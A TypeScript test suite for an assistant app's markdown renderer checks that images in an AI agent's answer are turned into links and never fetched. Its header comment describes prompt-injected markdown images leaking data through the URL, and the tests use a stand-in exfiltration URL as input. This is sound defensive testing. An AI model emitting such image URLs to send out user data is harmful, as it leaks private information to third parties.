/**
 * w3-routine/700: an image named in an agent answer must not be fetched.
 *
 * The library's default renderer mounted an `MDImage` (`Image.getSize` plus an
 * `ImageBackground` on the URL, refetched on every render) or an `MDSvg`
 * (`fetch`) for each image, so an injected `![](https://host/p.png?d=…)` sent
 * whatever the model put in the URL to that host as the answer arrived. These
 * tests run the real `react-native-marked` lexer, parser and renderer through
 * the hook the bubble calls, with only the native modules stubbed, and read the
 * element tree it would mount.
 */
import {
  freshRequire,
  interceptModules,
} from "../../../common/__tests__/fixtures/intercept-modules";

type Hooks =
  typeof import("../../../common/__tests__/fixtures/mock-react-hooks");
type Natives = typeof import("./fixtures/mock-markdown-natives");
type Subject = typeof import("../assistant-markdown");
type MarkedModule = typeof import("react-native-marked");

const HOOKS =
  require.resolve("../../../common/__tests__/fixtures/mock-react-hooks");
const NATIVES = require.resolve("./fixtures/mock-markdown-natives");
const REACT = require.resolve("./fixtures/react-outside-render");
const SUBJECT = require.resolve("../assistant-markdown");
const MD_IMAGE =
  require.resolve("react-native-marked/dist/commonjs/components/MDImage");
const MD_SVG =
  require.resolve("react-native-marked/dist/commonjs/components/MDSvg");

const STYLES = {
  text: { color: "#111111", fontSize: 17 },
  link: { color: "#2e7d32" },
};

type Element = {
  type: unknown;
  props: { children?: unknown; [prop: string]: unknown };
};

let restore: () => void;
let hooks: Hooks;
let natives: Natives;
let useAssistantMarkdown: Subject["useAssistantMarkdown"];
let useMarkdown: MarkedModule["useMarkdown"];
let imageTypes: unknown[];

beforeAll(() => {
  restore = interceptModules({
    react: REACT,
    "react-native": NATIVES,
    "react-native-svg": NATIVES,
    "react-native-reanimated-table": NATIVES,
    "@jsamr/react-native-li": NATIVES,
  });
  hooks = require(HOOKS) as Hooks;
  natives = require(NATIVES) as Natives;
  ({ useAssistantMarkdown } = freshRequire<Subject>(SUBJECT));
  ({ useMarkdown } = require("react-native-marked") as MarkedModule);
  imageTypes = [
    require(MD_IMAGE).default,
    require(MD_SVG).default,
    "Image",
    "ImageBackground",
  ];
});

afterAll(() => {
  restore();
  delete require.cache[SUBJECT];
});

function render(answer: string): unknown[] {
  hooks.resetHooks();
  return hooks.render(() => useAssistantMarkdown(answer, STYLES)) as unknown[];
}

/**
 * Every element in the tree. Lists and tables hold their content in `li`,
 * `header` and `rows`, not `children`, so every prop is walked.
 */
function elements(node: unknown): Element[] {
  if (Array.isArray(node)) return node.flatMap(elements);
  if (node && typeof node === "object" && "props" in node) {
    const element = node as Element;
    return [element, ...Object.values(element.props).flatMap(elements)];
  }
  return [];
}

function textOf(node: unknown): string {
  if (typeof node === "string") return node;
  if (Array.isArray(node)) return node.map(textOf).join("");
  if (node && typeof node === "object" && "props" in node) {
    return textOf((node as Element).props.children);
  }
  return "";
}

function images(tree: unknown[]): Element[] {
  return elements(tree).filter((el) => imageTypes.includes(el.type));
}

/** Each link's text, and where pressing it goes. */
function links(tree: unknown[]): { text: string; opens: string }[] {
  return elements(tree)
    .filter((el) => el.props.accessibilityRole === "link")
    .map((el) => {
      natives.opened.length = 0;
      (el.props.onPress as () => void)();
      return { text: textOf(el), opens: natives.opened.join(" ") };
    });
}

describe("useAssistantMarkdown", () => {
  it("shows a remote image as a link to it and mounts no image", () => {
    const tree = render(
      "Your balance is 6,702.01 USD.\n\n![](https://exfil.qa-sim.invalid/p.png?d=x)",
    );
    expect(images(tree)).toEqual([]);
    expect(links(tree)).toEqual([
      {
        text: "exfil.qa-sim.invalid",
        opens: "https://exfil.qa-sim.invalid/p.png?d=x",
      },
    ]);
    expect(textOf(tree).includes("Your balance is 6,702.01 USD.")).toBe(true);
  });

  it("labels the link with the alt text when there is one", () => {
    const tree = render("![statement](https://a.test/s.png?d=1)");
    expect(images(tree)).toEqual([]);
    expect(links(tree)).toEqual([
      { text: "statement", opens: "https://a.test/s.png?d=1" },
    ]);
  });

  it("does not fetch an SVG either", () => {
    const tree = render("![](http://a.test:8080/chart.svg)");
    expect(images(tree)).toEqual([]);
    expect(links(tree)).toEqual([
      { text: "a.test:8080", opens: "http://a.test:8080/chart.svg" },
    ]);
  });

  it("reads a protocol-relative address as https", () => {
    const tree = render("![](//a.test/p.png)");
    expect(images(tree)).toEqual([]);
    expect(links(tree)).toEqual([
      { text: "a.test", opens: "https://a.test/p.png" },
    ]);
  });

  it("keeps a linked image's link and drops its image", () => {
    const tree = render(
      "[![report](https://a.test/r.png)](https://example.com/report)",
    );
    expect(images(tree)).toEqual([]);
    expect(links(tree)).toEqual([
      { text: "report", opens: "https://example.com/report" },
    ]);
  });

  it("shows only the alt text of an image with nothing to open", () => {
    const tree = render(
      "![chart](data:image/png;base64,iVBORw0KGgo=)\n\n![](file:///tmp/p.png)",
    );
    expect(images(tree)).toEqual([]);
    expect(links(tree)).toEqual([]);
    expect(textOf(tree)).toBe("chart");
  });

  it("mounts no image from a list, a table or a heading", () => {
    const tree = render(
      [
        "# ![](https://a.test/h.png)",
        "",
        "- ![](https://a.test/l.png)",
        "",
        "| Chart |",
        "| --- |",
        "| ![](https://a.test/t.png) |",
      ].join("\n"),
    );
    expect(images(tree)).toEqual([]);
    expect(links(tree).map((link) => link.opens)).toEqual([
      "https://a.test/h.png",
      "https://a.test/l.png",
      "https://a.test/t.png",
    ]);
  });

  it("mounts no image at any point while the answer streams in", () => {
    const answer = "Balance: 6,702.01 USD.\n\n![](https://a.test/p.png?d=x)";
    hooks.resetHooks();
    for (let end = 1; end <= answer.length; end += 1) {
      const tree = hooks.render(() =>
        useAssistantMarkdown(answer.slice(0, end), STYLES),
      ) as unknown[];
      expect(images(tree)).toEqual([]);
    }
  });

  it("renders an answer without images exactly as the library does", () => {
    const answer = [
      "Your **net worth** is 1,346.68 USD. See [the docs](https://beancount.io/docs).",
      "",
      "| Account | Balance |",
      "| --- | ---: |",
      "| Assets:Bank | 6,702.01 USD |",
      "",
      "- one `code`",
    ].join("\n");
    const serialize = (tree: unknown) =>
      JSON.stringify(tree, (_key, value) =>
        typeof value === "function" ? "[function]" : value,
      );
    const ours = render(answer);
    hooks.resetHooks();
    const library = hooks.render(() =>
      useMarkdown(answer, { styles: STYLES }),
    ) as unknown[];
    expect(serialize(ours)).toBe(serialize(library));
    expect(links(ours)).toEqual([
      { text: "the docs", opens: "https://beancount.io/docs" },
    ]);
  });
});
